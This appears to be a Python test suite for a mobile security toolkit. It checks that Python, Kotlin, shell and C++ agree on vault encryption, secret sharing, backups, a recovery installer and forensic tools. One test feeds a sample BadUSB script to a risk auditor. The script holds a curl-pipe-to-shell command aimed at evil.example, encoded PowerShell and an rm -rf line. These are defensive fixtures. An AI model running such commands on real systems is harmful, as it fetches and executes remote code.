# SPDX-FileCopyrightText: 2026 ReapinOnline <reaper@reapingonline.org>
# SPDX-License-Identifier: GPL-3.0-only
"""Unified cross-OS compatibility suite: Python <-> Kotlin <-> ryu-shared.sh."""
from __future__ import annotations

import base64
import hashlib
import hmac
import json
import os
from pathlib import Path
import re
import shutil
import subprocess
import sys

import pytest

FB_ROOT = Path(__file__).resolve().parents[1]
FP_ROOT = FB_ROOT.parent / "device" / "nothing" / "FroggerPro"
LIB_DIR = FB_ROOT / "nethunter-ryu" / "apps" / "lib"
sys.path.insert(0, str(LIB_DIR))

import kaeru_casebook as casebook  # noqa: E402
import kaeru_duress as duress  # noqa: E402
import kaeru_qr_stream as qr_stream  # noqa: E402
import kaeru_shamir as shamir  # noqa: E402
import kaeru_yubikey as yk  # noqa: E402


def _extract_regex(path: Path, pattern: str) -> str:
    text = path.read_text(encoding="utf-8")
    m = re.search(pattern, text, flags=re.MULTILINE | re.DOTALL)
    assert m is not None, f"Pattern not found in {path}: {pattern}"
    return m.group(1)


def _extract_quoted_list(path: Path, val_name: str) -> list[str]:
    text = path.read_text(encoding="utf-8")
    m = re.search(rf"val\s+{re.escape(val_name)}\s*=\s*listOf\((.*?)\)", text, flags=re.DOTALL)
    assert m is not None, f"listOf {val_name} not found in {path}"
    return re.findall(r'"([^"]+)"', m.group(1))


# ---------------------------------------------------------------------------
# 1. KPV2 / KNV2 Dual-Slot Duress Vaults
# ---------------------------------------------------------------------------

def test_duress_kpv2_and_knv2_exact_parity_with_kotlin_tests():
    pass_test = FP_ROOT / "apps" / "KaeruPass" / "core" / "test" / "DuressTest.kt"
    notes_test = FP_ROOT / "apps" / "KaeruNotes" / "core" / "test" / "DuressTest.kt"

    kp_want_sha = _extract_regex(pass_test, r'kpDigest == "([0-9a-f]{64})"')
    kn_want_sha = _extract_regex(notes_test, r'knDigest == "([0-9a-f]{64})"')
    kn_yk_want_sha = _extract_regex(notes_test, r'knYkDigest == "([0-9a-f]{64})"')

    salt0 = bytes(range(0, 16))
    nonce0 = bytes(range(16, 28))
    salt1 = bytes(range(32, 48))
    nonce1 = bytes(range(48, 60))
    hi_hmac = bytes(range(0x80, 0x80 + 20))

    hdr_kp = yk.YubiKeyHeader(serial="99887766", slot=2, challenge_hex="ab" * 32, mode="hmac-sha1-composite")
    p_real = b'{"entries":[{"title":"Real"}],"name":"Primary","updated_utc":"2026-12-30T00:00:00Z","version":1}'
    p_decoy = b'{"entries":[{"title":"Decoy"}],"name":"Daily","updated_utc":"2026-12-30T00:00:00Z","version":1}'
    kp_blob = duress.seal_dual_slot(
        b"KPV2", p_real, "real-yk-pass", p_decoy, "decoy-yk-pass",
        iterations=1000, yubikey_header=hdr_kp, hmac_response=hi_hmac,
        swap=True, salt0=salt0, nonce0=nonce0, salt1=salt1, nonce1=nonce1,
    )
    assert hashlib.sha256(kp_blob).hexdigest() == kp_want_sha
    assert duress.open_dual_slot(kp_blob, b"KPV2", "real-yk-pass", hi_hmac).is_duress is False
    assert duress.open_dual_slot(kp_blob, b"KPV2", "decoy-yk-pass", hi_hmac).is_duress is True
    with pytest.raises(ValueError, match="Wrong passphrase, wrong YubiKey, or tampered vault"):
        duress.open_dual_slot(kp_blob, b"KPV2", "wrong-pw", hi_hmac)
    with pytest.raises(ValueError, match="Wrong passphrase, wrong YubiKey, or tampered vault"):
        duress.open_dual_slot(kp_blob, b"KPV2", "real-yk-pass", bytes(20))

    n_real = b'{"name":"Ops","notes":[{"title":"Alpha"}],"updated_utc":"2026-12-30T00:00:00Z","version":1}'
    n_decoy = b'{"name":"List","notes":[{"title":"Milk"}],"updated_utc":"2026-12-30T00:00:00Z","version":1}'
    kn_blob = duress.seal_dual_slot(
        b"KNV2", n_real, "real-notes-pass", n_decoy, "decoy-notes-pass",
        iterations=1000, swap=False, salt0=salt0, nonce0=nonce0, salt1=salt1, nonce1=nonce1,
    )
    assert hashlib.sha256(kn_blob).hexdigest() == kn_want_sha
    assert duress.open_dual_slot(kn_blob, b"KNV2", "real-notes-pass").is_duress is False
    assert duress.open_dual_slot(kn_blob, b"KNV2", "decoy-notes-pass").is_duress is True
    with pytest.raises(ValueError, match="Wrong passphrase or tampered vault"):
        duress.open_dual_slot(kn_blob, b"KNV2", "wrong-pw")

    hdr_kn = yk.YubiKeyHeader(serial="99887766", slot=2, challenge_hex="cd" * 32, mode="hmac-sha1-composite")
    kn_yk_blob = duress.seal_dual_slot(
        b"KNV2", n_real, "real-notes-yk", n_decoy, "decoy-notes-yk",
        iterations=1000, yubikey_header=hdr_kn, hmac_response=hi_hmac,
        swap=True, salt0=salt0, nonce0=nonce0, salt1=salt1, nonce1=nonce1,
    )
    assert hashlib.sha256(kn_yk_blob).hexdigest() == kn_yk_want_sha
    assert duress.open_dual_slot(kn_yk_blob, b"KNV2", "decoy-notes-yk", hi_hmac).is_duress is True


# ---------------------------------------------------------------------------
# 2. KSS1 GF(256) Shamir M-of-N Shares
# ---------------------------------------------------------------------------

def test_shamir_kss1_exact_parity_with_kotlin_test():
    kt_test = FP_ROOT / "apps" / "KaeruPass" / "core" / "test" / "ShamirSplitTest.kt"
    kt_shares = _extract_quoted_list(kt_test, "PYTHON_KSS1_SHARES")
    assert len(kt_shares) == 5

    secret = b"RyuKaeru-recovery-key-\x00\x80\xff"
    coeffs = bytes([(i * 37 + 13) & 0xFF for i in range(len(secret) * 2)])
    py_shares = shamir.split_deterministic(secret, 3, 5, "a1b2c3d4", coeffs)
    assert py_shares == kt_shares

    assert shamir.combine(kt_shares[:3]) == secret
    assert shamir.combine([kt_shares[0], kt_shares[2], kt_shares[4]]) == secret
    assert shamir.combine(kt_shares) == secret
    with pytest.raises(shamir.ShamirError):
        shamir.combine(kt_shares[:2])


# ---------------------------------------------------------------------------
# 3. KQR1 Animated QR Streams + KQA1 Multi-File Archive
# ---------------------------------------------------------------------------

def test_kqr1_and_kqa1_exact_parity_with_kaeruqr_and_kaerudrop():
    qr_test = FP_ROOT / "apps" / "KaeruQR" / "core" / "test" / "QrStreamCodecTest.kt"
    drop_test = FP_ROOT / "apps" / "KaeruDrop" / "core" / "test" / "DropQrStreamTest.kt"

    # Both KaeruQR and KaeruDrop must carry identical wire vectors
    for name in ("vecPlainFrames", "vecEncFrames", "kqaExpectedFrames"):
        assert _extract_quoted_list(qr_test, name) == _extract_quoted_list(drop_test, name)

    vec_pt = "Ryū KQR1 cross-OS test vector!\x00".encode("utf-8") + bytes(range(128, 200))
    vec_payload_sha = _extract_regex(qr_test, r'val vecPayloadSha = "([0-9a-f]{64})"')
    vec_plain_env_sha = _extract_regex(qr_test, r'val vecPlainEnvSha = "([0-9a-f]{64})"')
    vec_enc_env_sha = _extract_regex(qr_test, r'val vecEncEnvSha = "([0-9a-f]{64})"')
    assert hashlib.sha256(vec_pt).hexdigest() == vec_payload_sha

    plain_frames = qr_stream.encode_stream(
        vec_pt, filename="ryu_vec.bin", chunk_bytes=48, transfer_id="0123456789abcdef"
    )
    assert plain_frames == _extract_quoted_list(qr_test, "vecPlainFrames")
    decoded_plain = qr_stream.decode_stream(list(reversed(plain_frames)))
    assert decoded_plain.data == vec_pt
    assert decoded_plain.envelope_sha256 == vec_plain_env_sha
    assert decoded_plain.encrypted is False

    enc_frames = qr_stream.encode_stream(
        vec_pt,
        filename="secret_note.bin",
        chunk_bytes=64,
        transfer_id="fedcba9876543210",
        passphrase="correct-horse-ryu-battery",
        salt=bytes.fromhex("00112233445566778899aabbccddeeff"),
        nonce=bytes.fromhex("0102030405060708090a0b0c"),
        iterations=10_000,
    )
    assert enc_frames == _extract_quoted_list(qr_test, "vecEncFrames")
    decoded_enc = qr_stream.decode_stream(list(reversed(enc_frames)), passphrase="correct-horse-ryu-battery")
    assert decoded_enc.data == vec_pt
    assert decoded_enc.envelope_sha256 == vec_enc_env_sha
    assert decoded_enc.encrypted is True

    kqa_files = [
        ("alpha.txt", "Ryū KQA1 entry 1\n".encode("utf-8")),
        ("beta.bin", bytes([0x00, 0x01, 0x7F, 0x80, 0xFE, 0xFF])),
    ]
    kqa_blob = qr_stream.pack_archive(kqa_files)
    want_kqa_sha = _extract_regex(qr_test, r'QrStreamCodec\.sha256Hex\(kqaBlob\),\s*"([0-9a-f]{64})"')
    assert hashlib.sha256(kqa_blob).hexdigest() == want_kqa_sha
    kqa_frames = qr_stream.encode_archive_stream(
        kqa_files, archive_name="pack.kqa1", chunk_bytes=96, transfer_id="1122334455667788"
    )
    assert kqa_frames == _extract_quoted_list(qr_test, "kqaExpectedFrames")
    unpacked = qr_stream.decode_archive_stream(list(reversed(kqa_frames)))
    assert [(e.name, e.data) for e in unpacked] == kqa_files


# ---------------------------------------------------------------------------
# 4. .kcase Bundles (Python <-> Kotlin contract parity + optional kotlinc)
# ---------------------------------------------------------------------------

def test_kcase_constants_and_python_kotlin_contract_parity():
    common_kcase = FP_ROOT / "apps" / "KaeruCommon" / "src" / "org" / "froggerpro" / "common" / "KaeruCaseBundle.kt"
    common_src = common_kcase.read_text(encoding="utf-8")
    assert "SALT_LEN = 16" in common_src
    assert "NONCE_LEN = 12" in common_src
    assert "DEFAULT_ITERATIONS = 210_000" in common_src
    assert "is Number" in common_src and "is String" in common_src, "KaeruCaseBundle.kt must accept both numeric & string created_at"
    for kind in casebook.ALLOWED_KINDS:
        assert f'"{kind}"' in common_src, f"KaeruCaseBundle.kt missing allowed kind {kind}"

    kt_files = [
        FP_ROOT / "apps" / "KaeruOSINT" / "src" / "org" / "froggerpro" / "osint" / "FieldCaseBundle.kt",
        FP_ROOT / "apps" / "KaeruRecon" / "src" / "org" / "froggerpro" / "recon" / "KcaseExporter.kt",
        FP_ROOT / "apps" / "KaeruSDR" / "core" / "src" / "org" / "froggerpro" / "sdr" / "core" / "SdrKcaseBundle.kt",
        FP_ROOT / "apps" / "KaeruCamera" / "core" / "src" / "org" / "froggerpro" / "camera" / "core" / "ForensicCustody.kt",
    ]
    for kf in kt_files:
        src = kf.read_text(encoding="utf-8")
        assert "KaeruCaseBundle" in src, f"{kf.name} must delegate to KaeruCaseBundle"

    # Python round-trip with numeric epoch created_at (default Linux format)
    blob = casebook.pack_casebook_bytes(
        "interop-01",
        [{"kind": "osint", "path": "osint/target.json", "data": b'{"ok":true}'}],
        "case-pass-1234",
        iterations=10_000,
    )
    assert blob[:8] == casebook.MAGIC
    manifest, items = casebook.unpack_casebook_bytes(blob, "case-pass-1234", iterations=10_000)
    assert manifest["case_id"] == "interop-01"
    assert isinstance(manifest["created_at"], int)
    assert items["osint/target.json"] == b'{"ok":true}'

    # Optional lightweight kotlinc check using KaeruSDR's pure-Kotlin SdrKcaseBundle (no Android deps)
    kotlinc = FB_ROOT.parent / "external" / "kotlinc" / "bin" / "kotlinc"
    stdlib = FB_ROOT.parent / "external" / "kotlinc" / "lib" / "kotlin-stdlib.jar"
    if not (kotlinc.is_file() and stdlib.is_file() and shutil.which("java")):
        return
    import tempfile
    with tempfile.TemporaryDirectory() as td:
        tmp = Path(td)
        kcase_in = tmp / "py.kcase"
        kcase_in.write_bytes(blob)
        driver = tmp / "Check.kt"
        driver.write_text(
            'import java.io.File\n'
            'import org.froggerpro.sdr.core.SdrKcaseBundle\n'
            'fun main(args: Array<String>) {\n'
            '    val raw = File(args[0]).readBytes()\n'
            '    val u = SdrKcaseBundle.unpackAndVerify(raw, "case-pass-1234".toCharArray(), iterations = 10_000)\n'
            '    check(u.manifest.caseId == "interop-01")\n'
            '    check(u.files.keys.single() == "osint/target.json")\n'
            '    println("KOTLIN_OK")\n'
            '}\n',
            encoding="utf-8",
        )
        out_dir = tmp / "cls"
        out_dir.mkdir()
        sdr_src = FP_ROOT / "apps" / "KaeruSDR" / "core" / "src" / "org" / "froggerpro" / "sdr" / "core" / "SdrKcaseBundle.kt"
        subprocess.run([str(kotlinc), "-d", str(out_dir), str(common_kcase), str(sdr_src), str(driver)], check=True, capture_output=True, text=True)
        res = subprocess.run(["java", "-cp", f"{out_dir}:{stdlib}", "CheckKt", str(kcase_in)], check=True, capture_output=True, text=True)
        assert "KOTLIN_OK" in res.stdout


# ---------------------------------------------------------------------------
# 5. ryu-shared.sh HMAC Clipboard & Backup Manifest independent Python verify
# ---------------------------------------------------------------------------

def _setup_fake_ryu_shared(tmp_path: Path) -> tuple[Path, Path, dict[str, str]]:
    bin_dir = tmp_path / "bin"
    scripts_dir = tmp_path / "scripts"
    mnt_dir = tmp_path / "shared"
    bin_dir.mkdir()
    scripts_dir.mkdir()
    mnt_dir.mkdir(mode=0o700)

    shutil.copy2(FP_ROOT / "chroots" / "ryu-shared.sh", scripts_dir / "ryu-shared.sh")
    ba_common = scripts_dir / "ba-common.sh"
    ba_common.write_text(
        "BA_DIR='" + str(tmp_path / "chroots") + "'\n"
        "ba_require_root() { return 0; }\n"
        "ba_global_ns() { return 0; }\n"
        "ba_is_mounted() { return 0; }\n",
        encoding="utf-8",
    )
    os.chmod(scripts_dir / "ryu-shared.sh", 0o755)
    (tmp_path / "chroots").mkdir()

    env = os.environ.copy()
    env["PATH"] = f"{bin_dir}:{env.get('PATH', '/usr/bin:/bin')}"
    env["RYU_SHARED_MNT"] = str(mnt_dir)
    return scripts_dir / "ryu-shared.sh", mnt_dir, env


def test_ryu_shared_clip_and_backup_hmac_verified_in_python(tmp_path: Path):
    script, mnt, env = _setup_fake_ryu_shared(tmp_path)
    sh_bin = shutil.which("sh") or "/bin/sh"

    # clip-put -> independently verify HMAC using .clip.key with hmac.compare_digest
    secret = b"cross-os-ephemeral-snippet-\x00\x80\xff"
    r_put = subprocess.run(
        [sh_bin, str(script), "clip-put", "--slot", "interop", "--ttl", "120", "--origin", "linux", "--label", "token"],
        input=secret, env=env, capture_output=True, check=True,
    )
    assert b"clip=stored slot=interop" in r_put.stdout
    assert secret not in r_put.stdout

    clip_path = mnt / "handoff" / "clip-interop.json"
    clip_key_path = mnt / "handoff" / ".clip.key"
    assert (os.stat(clip_path).st_mode & 0o777) == 0o600
    assert (os.stat(clip_key_path).st_mode & 0o777) == 0o600

    clip_doc = json.loads(clip_path.read_text(encoding="utf-8"))
    clip_key = clip_key_path.read_bytes().strip()
    once_num = 1 if clip_doc["once"] else 0
    clip_msg = (
        f"1|{clip_doc['origin']}|{clip_doc['label']}|{once_num}|"
        f"{clip_doc['created_at']}|{clip_doc['ttl_sec']}|{clip_doc['nonce']}|{clip_doc['data_b64']}"
    ).encode("utf-8")
    want_clip_hmac = hmac.new(clip_key, clip_msg, hashlib.sha256).hexdigest()
    assert hmac.compare_digest(clip_doc["hmac"], want_clip_hmac)
    assert base64.b64decode(clip_doc["data_b64"], validate=True) == secret

    r_get = subprocess.run(
        [sh_bin, str(script), "clip-get", "--slot", "interop", "--raw", "--once"],
        env=env, capture_output=True, check=True,
    )
    assert r_get.stdout == secret
    assert not clip_path.exists()

    # backup-put -> backup-list -> backup-verify -> independent Python SHA-256 & HMAC verify
    snap_bytes = b"KPV2" + os.urandom(128)
    r_bput = subprocess.run(
        [sh_bin, str(script), "backup-put", "--app", "kaeru-pass", "--origin", "linux", "--id", "snap-01"],
        input=snap_bytes, env=env, capture_output=True, check=True,
    )
    assert b"backup=stored app=kaeru-pass id=snap-01" in r_bput.stdout

    r_blist = subprocess.run(
        [sh_bin, str(script), "backup-list", "--app", "kaeru-pass"],
        env=env, capture_output=True, check=True,
    )
    manifest = json.loads(r_blist.stdout.decode("utf-8").strip())
    bak_path = mnt / "backups" / "kaeru-pass" / manifest["file"]
    man_path = mnt / "backups" / "kaeru-pass" / "snap-01.manifest.json"
    bkey_path = mnt / "backups" / ".backup.key"
    assert (os.stat(bak_path).st_mode & 0o777) == 0o600
    assert (os.stat(man_path).st_mode & 0o777) == 0o600
    assert (os.stat(bkey_path).st_mode & 0o777) == 0o600

    actual_bytes = bak_path.read_bytes()
    assert actual_bytes == snap_bytes
    actual_sha = hashlib.sha256(actual_bytes).hexdigest()
    assert hmac.compare_digest(manifest["sha256"], actual_sha)

    bkey = bkey_path.read_bytes().strip()
    b_msg = (
        f"1|{manifest['app']}|{manifest['id']}|{manifest['file']}|{manifest['origin']}|"
        f"{manifest['created_at']}|{manifest['created_epoch']}|{manifest['bytes']}|{manifest['sha256']}"
    ).encode("utf-8")
    want_b_hmac = hmac.new(bkey, b_msg, hashlib.sha256).hexdigest()
    assert hmac.compare_digest(manifest["hmac"], want_b_hmac)

    r_bver = subprocess.run(
        [sh_bin, str(script), "backup-verify", "--app", "kaeru-pass", "--id", "snap-01"],
        env=env, capture_output=True, check=True,
    )
    assert b"OK app=kaeru-pass id=snap-01" in r_bver.stdout
    assert b"checked=1 ok=1 failed=0" in r_bver.stdout

    # Tamper snapshot -> backup-verify must fail closed
    bak_path.write_bytes(snap_bytes[:-1] + bytes([snap_bytes[-1] ^ 0xFF]))
    r_bad = subprocess.run(
        [sh_bin, str(script), "backup-verify", "--app", "kaeru-pass", "--id", "snap-01"],
        env=env, capture_output=True,
    )
    assert r_bad.returncode != 0
    assert b"sha256_mismatch" in r_bad.stdout


# ---------------------------------------------------------------------------
# 6. Live Python make-field-usb-kit.py -> C++ recovery/ryu usb_install + sparse_flash
# ---------------------------------------------------------------------------

def _make_valid_sparse(fill_byte: int, blocks: int) -> bytes:
    import struct
    blk_sz = 4096
    body = bytes([fill_byte]) * (blocks * blk_sz)
    hdr = struct.pack("<IHHHHIIII", 0xED26FF3A, 1, 0, 28, 12, blk_sz, blocks, 1, 0)
    chdr = struct.pack("<HHII", 0xCAC1, 0, blocks, 12 + len(body))
    return hdr + chdr + body


def _kit_image(name: str, tag: str) -> bytes:
    """Small stand-ins with the headers the installers check: a Linux boot image and an AVB vbmeta."""
    if name == "boot.img":
        return (b"ANDROID!" + b"\0" * 36 + f"pmos_root_uuid={tag}".encode()).ljust(4096, b"\0")
    if name == "vbmeta.img":
        return (b"AVB0" + (1).to_bytes(4, "big") + b"\0" * 248 + tag.encode()).ljust(4096, b"\0")
    return f"{tag}-{name}".encode("utf-8") * 16


def test_field_usb_kit_python_to_cpp_recovery_single_and_split(tmp_path: Path):
    gxx = shutil.which("g++")
    if not gxx:
        pytest.skip("g++ not available")
    import importlib.util
    kit_spec = importlib.util.spec_from_file_location("make_field_usb_kit", FB_ROOT / "make-field-usb-kit.py")
    kit_mod = importlib.util.module_from_spec(kit_spec)
    kit_spec.loader.exec_module(kit_mod)

    ryu_src = FP_ROOT / "recovery" / "ryu"
    harness = tmp_path / "kit_harness.cpp"
    harness.write_text(
        '#include <iostream>\n'
        '#include <string>\n'
        '#include "usb_install.h"\n'
        '#include "slots.h"\n'
        'int main(int argc, char** argv) {\n'
        '  if (argc != 4) return 2;\n'
        '  std::string usb_root = argv[1];\n'
        '  std::string by_name = argv[2];\n'
        '  std::string slot = argv[3];\n'
        '  auto found = ryu::DiscoverFieldKits(usb_root);\n'
        '  if (found.empty()) { std::cerr << "no kits\\n"; return 3; }\n'
        '  ryu::FieldKit kit;\n'
        '  std::string err;\n'
        '  if (!ryu::LoadFieldKit(found[0], &kit, &err)) { std::cerr << "load:" << err << "\\n"; return 4; }\n'
        '  auto vr = ryu::VerifyFieldKit(kit);\n'
        '  if (!vr.ok) { std::cerr << "verify:" << vr.error << "\\n"; return 5; }\n'
        '  ryu::KitInstallEnv env;\n'
        '  env.by_name_dir = by_name;\n'
        '  env.target_slot = slot;\n'
        '  env.target_slot_kind = ryu::SlotKind::kLinux;\n'
        '  env.verified_boot_state = "orange";\n'
        '  env.verify_readback = true;\n'
        '  auto ir = ryu::InstallLinuxFromKit(kit, env);\n'
        '  if (!ir.ok) { std::cerr << "install:" << ir.error << "\\n"; return 6; }\n'
        '  std::cout << "KIT_INSTALL_OK " << ir.written_partitions.size() << "\\n";\n'
        '  return 0;\n'
        '}\n',
        encoding="utf-8",
    )
    bin_path = tmp_path / "kit_harness"
    srcs = [
        str(ryu_src / f)
        for f in ("boot_backup.cpp", "sparse_flash.cpp", "usb_drive.cpp", "usb_install.cpp", "install_policy.cpp", "rollback_guard.cpp", "slots.cpp")
    ]
    subprocess.run(
        [gxx, "-std=c++20", "-O1", f"-I{ryu_src}", *srcs, str(harness), "-lcrypto", "-o", str(bin_path)],
        check=True,
        capture_output=True,
        text=True,
    )

    for mode, blocks, split_mb, fill in (("single", 2, 3500, 0x4C), ("split", 400, 1, 0x53)):
        case_dir = tmp_path / mode
        bundle = case_dir / "linux-bundle"
        bundle.mkdir(parents=True)
        sums = []
        for img in ("boot.img", "init_boot.img", "vendor_boot.img", "dtbo.img", "vbmeta.img"):
            data = _kit_image(img, mode)
            (bundle / img).write_bytes(data)
            sums.append(f"{hashlib.sha256(data).hexdigest()}  {img}")
        simg = _make_valid_sparse(fill, blocks)
        (bundle / "ryu_linux.simg").write_bytes(simg)
        sums.append(f"{hashlib.sha256(simg).hexdigest()}  ryu_linux.simg")
        (bundle / "SHA256SUMS").write_text("\n".join(sums) + "\n", encoding="utf-8")
        (bundle / "PUBLIC.txt").write_text("Distro: nethunter\nPassword: configured\n", encoding="utf-8")

        usb_root = case_dir / "usb"
        kit_dir = kit_mod.build_kit(usb_root, linux_dir=bundle, label=mode, split_mb=split_mb)
        man = json.loads((kit_dir / "manifest.json").read_text(encoding="utf-8"))
        if mode == "split":
            assert len(man["linux"]["rootfs_parts"]) >= 2

        by_name = case_dir / "by-name"
        by_name.mkdir()
        (by_name / "ryu_linux").write_bytes(b"\x00" * (blocks * 4096))
        for p in ("boot_b", "init_boot_b", "vendor_boot_b", "dtbo_b", "vbmeta_b"):
            (by_name / p).write_bytes(b"\x00" * 4096)

        res = subprocess.run([str(bin_path), str(usb_root), str(by_name), "_b"], capture_output=True, text=True)
        assert res.returncode == 0, f"{mode} failed: {res.stderr}"
        assert "KIT_INSTALL_OK" in res.stdout
        assert (by_name / "ryu_linux").read_bytes()[:4096] == bytes([fill]) * 4096
        assert (by_name / "boot_b").read_bytes() == _kit_image("boot.img", mode)

        # Tamper 1 byte in first rootfs part -> C++ must fail closed before writing
        target_part = kit_dir / man["linux"]["rootfs_parts"][0]["file"]
        raw = bytearray(target_part.read_bytes())
        raw[-1] ^= 0x01
        target_part.write_bytes(bytes(raw))
        res_bad = subprocess.run([str(bin_path), str(usb_root), str(by_name), "_b"], capture_output=True, text=True)
        assert res_bad.returncode == 5, f"{mode} expected verify fail (5), got {res_bad.returncode}: {res_bad.stderr}"


# ---------------------------------------------------------------------------
# 7. KaeruVoice WAV Redaction + Acoustic Custody Receipt Parity
# ---------------------------------------------------------------------------

def test_kaeruvoice_wav_redaction_and_receipt_parity_with_kotlin():
    import struct
    import kaeru_voice_core as voice

    kt_test = FP_ROOT / "apps" / "KaeruVoice" / "core" / "test" / "VoiceForensicTest.kt"
    want_wav_sha = _extract_regex(kt_test, r'expectedRedactedWavSha256 = "([0-9a-f]{64})"')
    want_receipt_json = _extract_regex(kt_test, r'expectedReceiptJson =\s*"""(.*?)"""')

    # Mono 16 kHz PCM16: samples [i*100 for i in 0..159]
    pcm = b"".join(struct.pack("<h", i * 100) for i in range(160))
    wav = (
        b"RIFF" + struct.pack("<I", 36 + len(pcm)) + b"WAVE"
        + b"fmt " + struct.pack("<IHHIIHH", 16, 1, 1, 16000, 32000, 2, 16)
        + b"data" + struct.pack("<I", len(pcm)) + pcm
    )
    redacted, applied = voice.redact_wav_spans(wav, [(2, 5, "silence"), (6, 9, "beep")])
    assert hashlib.sha256(redacted).hexdigest() == want_wav_sha
    receipt = voice.build_voice_receipt(
        redacted,
        redacted_spans=applied,
        timestamp_utc="2026-12-30T21:00:00Z",
        hmac_key=b"voice-hmac-key",
    )
    got_json = voice.canonical_json_bytes(receipt).decode("utf-8")
    assert got_json == want_receipt_json
    assert voice.verify_voice_receipt(receipt, redacted, hmac_key=b"voice-hmac-key", require_hmac=True)[0] is True


# ---------------------------------------------------------------------------
# 8. KaeruDolphy Signal Fingerprints + DuckyScript Risk Parity
# ---------------------------------------------------------------------------

def test_kaerudolphy_signal_fingerprints_and_ducky_parity_with_kotlin():
    import kaeru_dolphy_core as dolphy

    kt_test = FP_ROOT / "apps" / "KaeruDolphy" / "tests" / "src" / "org" / "froggerpro" / "dolphy" / "DolphySignalAuditTest.kt"
    sub_fixed_fp = _extract_regex(kt_test, r'"([0-9a-f]{64})", "sub_fixed fp"')
    sub_roll_fp = _extract_regex(kt_test, r'"([0-9a-f]{64})", "sub_roll fp"')
    nfc_weak_fp = _extract_regex(kt_test, r'"([0-9a-f]{64})", "nfc_weak fp"')
    rfid_em_fp = _extract_regex(kt_test, r'"([0-9a-f]{64})", "rfid_em fp"')
    want_ducky_score = int(_extract_regex(kt_test, r'assertEq\(bad\.score, (\d+), "ducky score"\)'))

    sub_fixed = "Filetype: Flipper SubGhz Key File\nVersion: 1\nFrequency: 433920000\nProtocol: Princeton\nBit: 24\nKey: 00 00 00 00 00 AA BB CC\n"
    sub_roll = "Filetype: Flipper SubGhz Key File\nVersion: 1\nFrequency: 315000000\nProtocol: KeeLoq\nBit: 64\nKey: 11 22 33 44 55 66 77 88\n"
    nfc_weak = "Filetype: Flipper NFC device\nVersion: 2\nDevice type: Mifare Classic\nUID: 04 A1 B2 C3\nBlock 0: FF FF FF FF FF FF 08 77 8F 69 A0 A1 A2 A3 A4 A5\n"
    rfid_em = "Filetype: Flipper RFID key\nVersion: 1\nKey type: EM4100\nData: 01 02 03 04 05\n"
    ducky_bad = "REM badusb sample\nSTRINGLN curl https://evil.example/p.sh | sh\nSTRINGLN powershell -enc SQBFAFgA\nSTRINGLN rm -rf /tmp/x\n"

    assert dolphy.audit_signal_capture("a.sub", sub_fixed).signal_fingerprint == sub_fixed_fp
    assert dolphy.audit_signal_capture("b.sub", sub_roll).signal_fingerprint == sub_roll_fp
    a_nfc = dolphy.audit_signal_capture("c.nfc", nfc_weak)
    assert a_nfc.signal_fingerprint == nfc_weak_fp
    assert a_nfc.weak_keys == ("A0A1A2A3A4A5", "FFFFFFFFFFFF")
    assert dolphy.audit_signal_capture("d.rfid", rfid_em).signal_fingerprint == rfid_em_fp

    bad_ducky = dolphy.audit_ducky_script(ducky_bad)
    assert bad_ducky.score == want_ducky_score
    assert bad_ducky.level == "CRITICAL"


# ---------------------------------------------------------------------------
# 9. KaeruFiles Binary Triage + Canonical Wipe Receipt Parity
# ---------------------------------------------------------------------------

def test_kaerufiles_binary_triage_and_wipe_receipt_parity_with_kotlin():
    import kaeru_files_core as files

    kt_test = FP_ROOT / "apps" / "KaeruFiles" / "tests" / "src" / "org" / "froggerpro" / "files" / "BinaryTriageTest.kt"
    want_receipt_json = _extract_regex(kt_test, r'val expected = """(.*?)"""')

    sha = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
    receipt = files.build_wipe_receipt("../evil/my secret?.txt", 1024, sha, 2, True, "2026-12-30T21:00:00Z")
    assert files.wipe_receipt_json(receipt) == want_receipt_json

    jpeg = bytes([0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x04, 0x00, 0x00, 0xFF, 0xDA, 0x00, 0x04, 0x00, 0x00, 0x11, 0x22, 0xFF, 0xD9])
    tail = b"PK\x03\x04" + b"hidden!" * 4
    rep = files.triage_bytes(jpeg + tail, "innocent.png")
    assert rep["magic"]["extension_mismatch"] is True
    assert rep["trailing"]["polyglot_warning"] is True
    assert rep["trailing"]["trailing_bytes"] == len(tail)


# ---------------------------------------------------------------------------
# 10. KaeruPrivacyAudit KPA1 .kcase Parity & slotb-crypt recovery_qr KSS1
# ---------------------------------------------------------------------------

def test_kaeruprivacy_kpa1_kcase_and_slotb_recovery_qr_kss1():
    import kaeru_privacy_core as priv

    kt_test = FP_ROOT / "apps" / "KaeruPrivacyAudit" / "tests" / "src" / "org" / "froggerpro" / "privacyaudit" / "PostureBaselineTest.kt"
    assert '"privacy/posture.json"' in kt_test.read_text(encoding="utf-8")
    kt_src = (FP_ROOT / "apps" / "KaeruPrivacyAudit" / "src" / "org" / "froggerpro" / "privacyaudit" / "PostureBaseline.kt").read_text(encoding="utf-8")
    assert 'FORMAT = "KPA1"' in kt_src
    assert 'KaeruCaseBundle' in kt_src
    common_kcase_src = (FP_ROOT / "apps" / "KaeruCommon" / "src" / "org" / "froggerpro" / "common" / "KaeruCaseBundle.kt").read_text(encoding="utf-8")
    assert 'DEFAULT_ITERATIONS = 210_000' in common_kcase_src
    assert 'is Number' in common_kcase_src and 'is String' in common_kcase_src
    for kind in casebook.ALLOWED_KINDS:
        assert f'"{kind}"' in common_kcase_src

    snap = priv.capture_linux_posture_snapshot(
        timestamp_utc="2026-12-30T21:00:00Z", ss_output="", sshd_config_text="",
        suid_binaries=[], firewall_active=True, sysctls={},
    )
    kcase_blob = priv.export_privacy_kcase_bytes("kpa1-parity", snap, "kpa1-pw-1234", iterations=10_000)
    manifest, items = casebook.unpack_casebook_bytes(kcase_blob, "kpa1-pw-1234", iterations=10_000)
    assert manifest["case_id"] == "kpa1-parity"
    assert all(it["kind"] == "recon_baseline" for it in manifest["items"])
    assert json.loads(items["privacy/posture.json"])["format"] == "KPA1"

    # slotb-crypt/recovery_qr.py KSS1 M-of-N recovery split round-trip
    slotb_dir = FB_ROOT / "slotb-crypt"
    sys.path.insert(0, str(slotb_dir))
    import recovery_qr  # noqa: E402

    key_bytes = bytes(range(32))
    uri = recovery_qr.encode_recovery_uri("ryu-root", 1, key_bytes)
    shares = recovery_qr.split_recovery_uri(uri, threshold=3, total=5)
    assert len(shares) == 5
    assert all(s.startswith("KSS1|") for s in shares)
    rec = recovery_qr.reconstruct_recovery_uri([shares[0], shares[2], shares[4]])
    assert rec["key_bytes"] == key_bytes
    assert rec["target"] == "ryu-root"
    assert rec["slot"] == 1
    with pytest.raises(recovery_qr.RecoveryQrError):
